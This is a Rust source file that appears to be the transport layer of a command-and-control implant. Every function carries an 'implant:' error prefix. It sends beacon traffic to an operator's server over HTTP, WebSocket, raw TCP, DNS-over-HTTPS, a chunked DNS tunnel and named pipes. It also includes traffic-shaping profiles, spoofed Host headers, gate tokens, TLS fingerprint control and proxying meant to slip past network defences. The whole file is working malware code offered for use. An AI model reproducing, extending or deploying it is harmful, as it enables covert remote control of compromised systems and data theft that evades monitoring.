//! Transport driver dispatch for Rust Workhorse carriers: HTTP(S), WebSocket,
//! length-prefixed TCP, RFC 8484 DoH and DNS TXT tunnel. Each carrier wraps the
//! same Noise-encrypted protobuf payloads in the gateway action frame format
//! and returns `(payload, status)` to the client.

use std::time::Duration;

use rand::RngCore;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::UdpSocket;

use crate::config::EndpointState;
use crate::dnstunnel;
use crate::dohwire;
use crate::proxy::{self, BoxStream, ProxyConfig};
use crate::shaping;
use crate::tls::TlsFingerprintConfig;
use crate::ws::{build_action_frame, decode_gateway_reply, WsClient};

#[derive(Debug, Clone)]
struct DnsEndpoint {
    addr: String,
    suffix: String,
    force_tcp: bool,
}

fn parse_dns_endpoint(raw: &str) -> Result<DnsEndpoint, String> {
    let u = url::Url::parse(raw.trim()).map_err(|e| format!("implant: dns endpoint parse: {e}"))?;
    if u.scheme().to_lowercase() != "dns" || u.host_str().is_none() {
        return Err(format!(
            "implant: dns endpoint must look like dns://host:port[/suffix] (got {raw:?})"
        ));
    }
    let host = u.host_str().unwrap_or_default();
    let port = u.port().unwrap_or(53);
    let addr = format!("{host}:{port}");
    let mut suffix = dnstunnel::parse_suffix_from_url_path(u.path());
    for (k, v) in u.query_pairs() {
        if k == "suffix" && !v.trim().is_empty() {
            suffix = v.to_string();
        }
    }
    let suffix = dnstunnel::normalize_suffix(&suffix).map_err(|e| format!("implant: dns suffix: {e}"))?;
    let mut force_tcp = false;
    for (k, v) in u.query_pairs() {
        if k == "tcp" {
            let lv = v.to_lowercase();
            force_tcp = lv == "1" || lv == "true" || lv == "yes";
        }
    }
    Ok(DnsEndpoint { addr, suffix, force_tcp })
}

fn doh_carrier_url(raw: &str) -> Result<String, String> {
    let u = url::Url::parse(raw.trim()).map_err(|e| format!("implant: doh endpoint parse: {e}"))?;
    let host = u
        .host_str()
        .ok_or_else(|| format!("implant: doh endpoint missing host {raw:?}"))?;
    let scheme = match u.scheme().to_lowercase().as_str() {
        "doh" | "dohs" | "https" => "https",
        "doh+http" | "http" => "http",
        other => return Err(format!("implant: unsupported doh scheme {other:?}")),
    };
    let authority = match u.port() {
        Some(p) => {
            if host.contains(':') {
                format!("[{host}]:{p}")
            } else {
                format!("{host}:{p}")
            }
        }
        None => {
            if host.contains(':') {
                format!("[{host}]")
            } else {
                host.to_string()
            }
        }
    };
    let mut path = u.path().to_string();
    if path.is_empty() || path == "/" {
        path = "/dns-query".into();
    }
    let mut out = format!("{scheme}://{authority}{path}");
    if let Some(q) = u.query() {
        out.push('?');
        out.push_str(q);
    }
    Ok(out)
}

fn ws_url_from_endpoint(raw: &str) -> String {
    let trimmed = raw.trim().trim_end_matches('/');
    let lower = trimmed.to_lowercase();
    let mut ws = if lower.starts_with("https://") {
        format!("wss://{}", &trimmed[8..])
    } else if lower.starts_with("http://") {
        format!("ws://{}", &trimmed[7..])
    } else {
        trimmed.to_string()
    };
    ws.push_str("/v1/ws");
    ws
}

fn tcp_carrier_addr(raw: &str) -> Result<(String, u16), String> {
    let u = url::Url::parse(raw.trim()).map_err(|e| format!("implant: tcp endpoint parse: {e}"))?;
    if u.scheme().to_lowercase() != "tcp" || u.host_str().is_none() {
        return Err(format!(
            "implant: tcp endpoint must look like tcp://host:port (got {raw:?})"
        ));
    }
    Ok((u.host_str().unwrap_or_default().to_string(), u.port().unwrap_or(0)))
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ShapingMode {
    Edge,
    Beacon,
}

#[derive(Clone, Copy)]
pub struct ShapingCtx<'a> {
    pub profile: &'a shaping::Profile,
    pub gate_key: &'a [u8],
    pub listener_id: &'a str,
    pub version: u32,
    pub mode: ShapingMode,
}

pub struct CarrierState {
    pub proxy: Option<ProxyConfig>,
    pub tls_fp: Option<TlsFingerprintConfig>,
    pub dns_tcp_preferred: bool,
    ws: Option<(String, WsClient)>,
    tcp: Option<(String, BoxStream)>,
}

impl CarrierState {
    pub fn new(proxy: Option<ProxyConfig>, tls_fp: Option<TlsFingerprintConfig>) -> Self {
        let dns_tcp_preferred = proxy.is_some();
        Self {
            proxy,
            tls_fp,
            dns_tcp_preferred,
            ws: None,
            tcp: None,
        }
    }

    pub fn reset(&mut self) {
        self.ws = None;
        self.tcp = None;
    }

    pub fn close_ws(&mut self) {
        self.ws = None;
    }

    pub async fn post(
        &mut self,
        http: &reqwest::Client,
        ep: &EndpointState,
        path: &str,
        body: Vec<u8>,
        transport_id: Option<&str>,
        shape: Option<ShapingCtx<'_>>,
    ) -> Result<(Vec<u8>, u16), String> {
        match ep.transport.as_str() {
            "tcp" => self.post_tcp(ep, body, transport_id).await,
            "doh" | "dohs" => self.post_doh(http, ep, body, transport_id).await,
            "dns" => self.post_dns(ep, body, transport_id).await,
            "pipe" => self.post_pipe(ep, path, body, transport_id).await,
            transport => {
                if let Some(ctx) = shape {
                    let ws_mode = matches!(transport, "ws" | "wss" | "edge-ws")
                        || (transport.is_empty() && ep.url.to_lowercase().starts_with("ws"))
                        || ((ep.url.to_lowercase().starts_with("ws://")
                            || ep.url.to_lowercase().starts_with("wss://"))
                            && matches!(transport, "" | "edge"));
                    if ws_mode {
                        self.post_shaped_ws(ep, body, transport_id, ctx).await
                    } else {
                        self.post_shaped_http(http, ep, body, transport_id, ctx).await
                    }
                } else if matches!(transport, "ws" | "wss" | "edge-ws") {
                    self.post_ws(ep, body, transport_id).await
                } else {
                    self.post_http(http, ep, path, body, transport_id).await
                }
            }
        }
    }

    async fn post_shaped_http(
        &self,
        http: &reqwest::Client,
        ep: &EndpointState,
        body: Vec<u8>,
        transport_id: Option<&str>,
        ctx: ShapingCtx<'_>,
    ) -> Result<(Vec<u8>, u16), String> {
        let now_ms = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_millis() as i64)
            .unwrap_or(0);
        let shaped = shaping::encode_request(ctx.profile, ctx.gate_key, ctx.listener_id, ctx.version, &body, now_ms)?;
        let mut url = format!("{}{}", ep.url.trim_end_matches('/'), shaped.path);
        if !shaped.query.is_empty() {
            url.push('?');
            url.push_str(&shaped.query);
        }
        let method = reqwest::Method::from_bytes(shaped.method.as_bytes())
            .map_err(|e| format!("implant: shaped method {:?}: {e}", shaped.method))?;
        let mut req = http.request(method, &url);
        for (k, v) in &shaped.header {
            if k.eq_ignore_ascii_case("host") {
                continue;
            }
            req = req.header(k, v);
        }
        if !shaped.host.is_empty() {
            req = req.header(reqwest::header::HOST, &shaped.host);
        }
        if let Some(tid) = transport_id {
            req = req.header("X-CS-Transport", tid);
        }
        let resp = req
            .body(shaped.body)
            .send()
            .await
            .map_err(|e| format!("implant: shaped post: {e}"))?;
        let status = resp.status().as_u16();
        let mut resp_headers = std::collections::BTreeMap::new();
        for (name, value) in resp.headers().iter() {
            if let Ok(v) = value.to_str() {
                resp_headers.insert(name.as_str().to_string(), v.to_string());
            }
        }
        let data = resp
            .bytes()
            .await
            .map_err(|e| format!("implant: shaped read response: {e}"))?
            .to_vec();
        if !(200..300).contains(&status) {
            if ctx.mode == ShapingMode::Beacon {
                return Ok((data, status));
            }
            return Err(format!("implant: edge response status {status}"));
        }
        let decoded = shaping::decode_response(ctx.profile, &resp_headers, &data)
            .map_err(|e| format!("implant: invalid shaped response: {e}"))?;
        Ok((decoded, status))
    }

    async fn post_shaped_ws(
        &mut self,
        ep: &EndpointState,
        body: Vec<u8>,
        transport_id: Option<&str>,
        ctx: ShapingCtx<'_>,
    ) -> Result<(Vec<u8>, u16), String> {
        let profile = ctx.profile;
        if !profile.method_allowed("GET") {
            return Err("implant: edge ws profile does not allow GET".into());
        }
        if profile.paths.is_empty() {
            return Err("implant: edge ws profile has no paths".into());
        }
        let body_placement = |p: &str| {
            matches!(
                p,
                shaping::PLACEMENT_JSON
                    | shaping::PLACEMENT_FORM
                    | shaping::PLACEMENT_TEMPLATE
                    | shaping::PLACEMENT_RAW
            )
        };
        if !body_placement(&profile.upstream.placement) || !body_placement(&profile.downstream.placement) {
            return Err("implant: edge ws shaped mode requires body placements".into());
        }
        let ws_base = format!("{}{}", ep.url.trim_end_matches('/'), profile.paths[0]);
        let host = profile.default_request_host();
        let cache_key = format!("shaped|{ws_base}|{host}|{}|{:?}", ctx.version, ctx.mode);
        if self.ws.as_ref().map(|(k, _)| k != &cache_key).unwrap_or(true) {
            self.ws = None;
            let now_secs = std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.as_secs() as i64)
                .unwrap_or(0);
            let (token, _) = shaping::generate_gate_token(profile, ctx.gate_key, ctx.listener_id, ctx.version, now_secs)?;
            let mut headers: Vec<(String, String)> = Vec::new();
            if !host.is_empty() {
                headers.push(("Host".into(), host.clone()));
            }
            let mut dial_url = ws_base.clone();
            if profile.gate.token_in == shaping::TOKEN_IN_QUERY {
                let sep = if dial_url.contains('?') { '&' } else { '?' };
                let encoded_token: String =
                    url::form_urlencoded::byte_serialize(token.as_bytes()).collect();
                dial_url.push_str(&format!("{sep}{}={encoded_token}", profile.gate.token_param));
            } else {
                headers.push((profile.gate.token_header.clone(), token));
            }
            let client = tokio::time::timeout(
                Duration::from_secs(20),
                WsClient::connect(&dial_url, &headers, self.tls_fp.as_ref(), self.proxy.as_ref()),
            )
            .await
            .map_err(|_| format!("implant: edge ws dial {dial_url}: timeout"))?
            .map_err(|e| format!("implant: edge ws dial {dial_url}: {e}"))?;
            self.ws = Some((cache_key, client));
        }
        let frame = build_action_frame(&body, transport_id);
        let now_ms = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_millis() as i64)
            .unwrap_or(0);
        let shaped = shaping::encode_request(profile, ctx.gate_key, ctx.listener_id, ctx.version, &frame, now_ms)?;
        let ws = &mut self.ws.as_mut().expect("ws cached").1;
        let raw = match ws.exchange_raw(&shaped.body).await {
            Ok(r) => r,
            Err(e) => {
                self.ws = None;
                return Err(format!("implant: edge ws exchange: {e}"));
            }
        };
        let decoded = match shaping::decode_response_payload(profile, &raw) {
            Ok(d) => d,
            Err(e) => {
                self.ws = None;
                return Err(format!("implant: invalid shaped ws response: {e}"));
            }
        };
        let (out, status, err_msg) = decode_gateway_reply(&decoded);
        if status == 500 && err_msg == "bad ws response prefix" && !decoded.is_empty() {
            // Edge backhaul WebSocket success replies carry the raw protobuf
            // payload without the gateway's 0x00 status prefix (edge errors
            // still use 0x01+status+message). Gateway WS replies include the
            // prefix, so accept both shapes.
            return Ok((decoded, 200));
        }
        if status != 200 {
            self.ws = None;
            return Ok((err_msg.into_bytes(), status));
        }
        Ok((out, status))
    }

    async fn post_http(
        &self,
        http: &reqwest::Client,
        ep: &EndpointState,
        path: &str,
        body: Vec<u8>,
        transport_id: Option<&str>,
    ) -> Result<(Vec<u8>, u16), String> {
        let url = format!("{}{}", ep.url.trim_end_matches('/'), path);
        let mut req = http
            .post(&url)
            .header("Content-Type", "application/x-protobuf")
            .body(body);
        if let Some(tid) = transport_id {
            req = req.header("X-CS-Transport", tid);
        }
        let resp = req
            .send()
            .await
            .map_err(|e| format!("http post {path}: {e}"))?;
        let status = resp.status().as_u16();
        let data = resp
            .bytes()
            .await
            .map_err(|e| format!("read response: {e}"))?
            .to_vec();
        Ok((data, status))
    }

    async fn post_ws(
        &mut self,
        ep: &EndpointState,
        body: Vec<u8>,
        transport_id: Option<&str>,
    ) -> Result<(Vec<u8>, u16), String> {
        let ws_url = ws_url_from_endpoint(&ep.url);
        if self.ws.as_ref().map(|(k, _)| k != &ws_url).unwrap_or(true) {
            self.ws = None;
            let client = tokio::time::timeout(
                Duration::from_secs(20),
                WsClient::connect(&ws_url, &[], self.tls_fp.as_ref(), self.proxy.as_ref()),
            )
            .await
            .map_err(|_| format!("implant: ws dial {ws_url}: timeout"))?
            .map_err(|e| format!("implant: ws dial {ws_url}: {e}"))?;
            self.ws = Some((ws_url.clone(), client));
        }
        let frame = build_action_frame(&body, transport_id);
        let ws = &mut self.ws.as_mut().expect("ws cached").1;
        let raw = match ws.exchange_raw(&frame).await {
            Ok(r) => r,
            Err(e) => {
                self.ws = None;
                return Err(format!("implant: ws exchange: {e}"));
            }
        };
        let (out, status, err_msg) = decode_gateway_reply(&raw);
        if status != 200 {
            self.ws = None;
            return Ok((err_msg.into_bytes(), status));
        }
        Ok((out, status))
    }

    async fn post_tcp(
        &mut self,
        ep: &EndpointState,
        body: Vec<u8>,
        transport_id: Option<&str>,
    ) -> Result<(Vec<u8>, u16), String> {
        let (host, port) = tcp_carrier_addr(&ep.url)?;
        let addr = format!("{host}:{port}");
        if self.tcp.as_ref().map(|(k, _)| k != &addr).unwrap_or(true) {
            self.tcp = None;
            let stream = proxy::dial_stream(&addr, false, None, self.proxy.as_ref()).await?;
            self.tcp = Some((addr.clone(), stream));
        }
        let frame = build_action_frame(&body, transport_id);
        if frame.len() > u32::MAX as usize {
            return Err("implant: tcp frame too large".into());
        }
        let (_, stream) = self.tcp.as_mut().expect("tcp cached");
        if let Err(e) = stream.write_all(&(frame.len() as u32).to_be_bytes()).await {
            self.tcp = None;
            return Err(format!("implant: tcp write: {e}"));
        }
        if let Err(e) = stream.write_all(&frame).await {
            self.tcp = None;
            return Err(format!("implant: tcp write: {e}"));
        }
        let mut hdr = [0u8; 4];
        if let Err(e) = tokio::time::timeout(Duration::from_secs(20), stream.read_exact(&mut hdr))
            .await
            .map_err(|_| "tcp read timeout".to_string())
            .and_then(|r| r.map_err(|e| e.to_string()))
        {
            self.tcp = None;
            return Err(format!("implant: tcp read length: {e}"));
        }
        let n = u32::from_be_bytes(hdr) as usize;
        if n == 0 || n > 8 << 20 {
            self.tcp = None;
            return Err(format!("implant: tcp reply frame size {n} out of range"));
        }
        let mut reply = vec![0u8; n];
        if let Err(e) = tokio::time::timeout(Duration::from_secs(20), stream.read_exact(&mut reply))
            .await
            .map_err(|_| "tcp read timeout".to_string())
            .and_then(|r| r.map_err(|e| e.to_string()))
        {
            self.tcp = None;
            return Err(format!("implant: tcp read reply: {e}"));
        }
        let (out, status, err_msg) = decode_gateway_reply(&reply);
        if status != 200 {
            self.tcp = None;
            return Ok((err_msg.into_bytes(), status));
        }
        Ok((out, status))
    }

    async fn post_pipe(
        &self,
        ep: &EndpointState,
        path: &str,
        body: Vec<u8>,
        transport_id: Option<&str>,
    ) -> Result<(Vec<u8>, u16), String> {
        let raw = ep.url.trim();
        let lower = raw.to_lowercase();
        let name = if lower.starts_with("pipe://") {
            raw[7..].trim().to_string()
        } else {
            raw.to_string()
        };
        let p = path.to_string();
        let tid = transport_id.map(|s| s.to_string());
        tokio::task::spawn_blocking(move || crate::pipe::pipe_http_exchange(&name, &p, &body, tid.as_deref()))
            .await
            .map_err(|e| format!("implant: pipe exchange join: {e}"))?
            .map_err(|e| format!("implant: pipe: {e}"))
    }

    async fn post_doh(
        &self,
        http: &reqwest::Client,
        ep: &EndpointState,
        body: Vec<u8>,
        transport_id: Option<&str>,
    ) -> Result<(Vec<u8>, u16), String> {
        let target = doh_carrier_url(&ep.url)?;
        let frame = build_action_frame(&body, transport_id);
        let query = dohwire::encode_query(&frame).map_err(|e| format!("implant: doh encode: {e}"))?;
        let resp = http
            .post(&target)
            .header("Content-Type", "application/dns-message")
            .header("Accept", "application/dns-message")
            .body(query)
            .send()
            .await
            .map_err(|e| format!("implant: doh post: {e}"))?;
        let status = resp.status().as_u16();
        let data = resp
            .bytes()
            .await
            .map_err(|e| format!("implant: doh read response: {e}"))?
            .to_vec();
        if status != 200 {
            return Err(format!("implant: doh response status {status}"));
        }
        let reply = dohwire::decode_response(&data).map_err(|e| format!("implant: doh decode: {e}"))?;
        let (out, st, err_msg) = decode_gateway_reply(&reply);
        if st != 200 {
            return Ok((err_msg.into_bytes(), st));
        }
        Ok((out, st))
    }

    async fn post_dns(
        &self,
        ep: &EndpointState,
        body: Vec<u8>,
        transport_id: Option<&str>,
    ) -> Result<(Vec<u8>, u16), String> {
        let cfg = parse_dns_endpoint(&ep.url)?;
        let frame = build_action_frame(&body, transport_id);
        let chunks = dnstunnel::split_chunks(&frame, dnstunnel::MAX_QUERY_CHUNK_BYTES);
        if chunks.is_empty() || chunks.len() > 4096 {
            return Err(format!(
                "implant: dns frame needs {} chunks (limit 4096)",
                chunks.len()
            ));
        }
        let mut udp_err: Option<String> = None;
        if !cfg.force_tcp && !self.dns_tcp_preferred {
            match self.dns_exchange_all(&cfg, &chunks, false).await {
                Ok(reply) => {
                    let (out, status, err_msg) = decode_gateway_reply(&reply);
                    if status != 200 {
                        return Ok((err_msg.into_bytes(), status));
                    }
                    return Ok((out, status));
                }
                Err(e) => {
                    if e != "implant: dns response truncated" {
                        udp_err = Some(e);
                    }
                }
            }
        }
        match self.dns_exchange_all(&cfg, &chunks, true).await {
            Ok(reply) => {
                let (out, status, err_msg) = decode_gateway_reply(&reply);
                if status != 200 {
                    return Ok((err_msg.into_bytes(), status));
                }
                Ok((out, status))
            }
            Err(e) => {
                if let Some(ue) = udp_err {
                    Err(format!("implant: dns udp: {ue}; tcp: {e}"))
                } else {
                    Err(format!("implant: dns: {e}"))
                }
            }
        }
    }

    async fn dns_exchange_all(
        &self,
        cfg: &DnsEndpoint,
        chunks: &[Vec<u8>],
        use_tcp: bool,
    ) -> Result<Vec<u8>, String> {
        let mut mid_bytes = [0u8; 2];
        rand::thread_rng().fill_bytes(&mut mid_bytes);
        let mid = u16::from_be_bytes(mid_bytes).max(1);
        let total = chunks.len() as u16;
        let mut final_reply: Option<dnstunnel::Reply> = None;
        for (i, chunk) in chunks.iter().enumerate() {
            let query = dnstunnel::build_query(mid, i as u16, total, false, chunk, &cfg.suffix)?;
            let qid = u16::from_be_bytes([query[0], query[1]]);
            let reply = self.dns_exchange(cfg, &query, use_tcp).await?;
            if reply.id != qid {
                return Err("implant: dns transaction id mismatch".into());
            }
            if reply.truncated {
                if !use_tcp {
                    return Err("implant: dns response truncated".into());
                }
                return Err("implant: dns tcp reply truncated".into());
            }
            if i < chunks.len() - 1 {
                if !reply.ack {
                    return Err(format!("implant: dns expected ack for chunk {i}"));
                }
                continue;
            }
            if reply.mid != mid {
                return Err("implant: dns message id mismatch".into());
            }
            if reply.ack {
                return Err("implant: dns missing final reply".into());
            }
            if reply.status != 0 {
                return Err(format!(
                    "implant: dns tunnel error: {}",
                    String::from_utf8_lossy(&reply.chunk).trim()
                ));
            }
            if reply.total == 0 || reply.seq != 0 {
                return Err("implant: dns invalid final reply header".into());
            }
            final_reply = Some(reply);
        }
        let final_reply = final_reply.ok_or_else(|| "implant: dns empty reply".to_string())?;
        let mut out = final_reply.chunk.clone();
        for seq in 1..final_reply.total {
            let query = dnstunnel::build_query(mid, seq, 0, true, &[], &cfg.suffix)?;
            let qid = u16::from_be_bytes([query[0], query[1]]);
            let reply = self.dns_exchange(cfg, &query, use_tcp).await?;
            if reply.id != qid {
                return Err("implant: dns fetch transaction id mismatch".into());
            }
            if reply.truncated {
                if !use_tcp {
                    return Err("implant: dns response truncated".into());
                }
                return Err("implant: dns fetch reply truncated".into());
            }
            if reply.mid != mid || reply.total != final_reply.total || reply.seq != seq {
                return Err(format!("implant: dns fetch header mismatch seq={seq}"));
            }
            if reply.status != 0 {
                return Err(format!(
                    "implant: dns fetch error: {}",
                    String::from_utf8_lossy(&reply.chunk).trim()
                ));
            }
            out.extend_from_slice(&reply.chunk);
        }
        Ok(out)
    }

    async fn dns_exchange(
        &self,
        cfg: &DnsEndpoint,
        query: &[u8],
        use_tcp: bool,
    ) -> Result<dnstunnel::Reply, String> {
        if use_tcp {
            let mut stream = tokio::time::timeout(
                Duration::from_secs(5),
                proxy::dial_stream(&cfg.addr, false, None, self.proxy.as_ref()),
            )
            .await
            .map_err(|_| "dns tcp dial timeout".to_string())?
            .map_err(|e| format!("dns tcp dial {}: {e}", cfg.addr))?;
            if query.len() > 0xffff {
                return Err("dnstunnel: message too large".into());
            }
            stream
                .write_all(&(query.len() as u16).to_be_bytes())
                .await
                .map_err(|e| format!("dns tcp write: {e}"))?;
            stream
                .write_all(query)
                .await
                .map_err(|e| format!("dns tcp write: {e}"))?;
            let mut hdr = [0u8; 2];
            tokio::time::timeout(Duration::from_secs(5), stream.read_exact(&mut hdr))
                .await
                .map_err(|_| "dns tcp read timeout".to_string())?
                .map_err(|e| format!("dns tcp read length: {e}"))?;
            let n = u16::from_be_bytes(hdr) as usize;
            if n < 12 || n > 8192 {
                return Err(format!("dns tcp response length {n} out of range"));
            }
            let mut buf = vec![0u8; n];
            tokio::time::timeout(Duration::from_secs(5), stream.read_exact(&mut buf))
                .await
                .map_err(|_| "dns tcp read timeout".to_string())?
                .map_err(|e| format!("dns tcp read response: {e}"))?;
            return dnstunnel::decode_response(&buf).map_err(|e| format!("dns tcp decode: {e}"));
        }
        let target = tokio::net::lookup_host(&cfg.addr)
            .await
            .map_err(|e| format!("dns udp resolve {}: {e}", cfg.addr))?
            .next()
            .ok_or_else(|| format!("dns udp resolve {}: no address", cfg.addr))?;
        let bind_addr = if target.is_ipv4() { "0.0.0.0:0" } else { "[::]:0" };
        let sock = UdpSocket::bind(bind_addr)
            .await
            .map_err(|e| format!("dns udp bind: {e}"))?;
        sock.connect(target)
            .await
            .map_err(|e| format!("dns udp connect: {e}"))?;
        sock.send(query)
            .await
            .map_err(|e| format!("dns udp write: {e}"))?;
        let mut buf = vec![0u8; 4096];
        let n = tokio::time::timeout(Duration::from_secs(5), sock.recv(&mut buf))
            .await
            .map_err(|_| "dns udp read timeout".to_string())?
            .map_err(|e| format!("dns udp read: {e}"))?;
        dnstunnel::decode_response(&buf[..n]).map_err(|e| format!("dns udp decode: {e}"))
    }
}
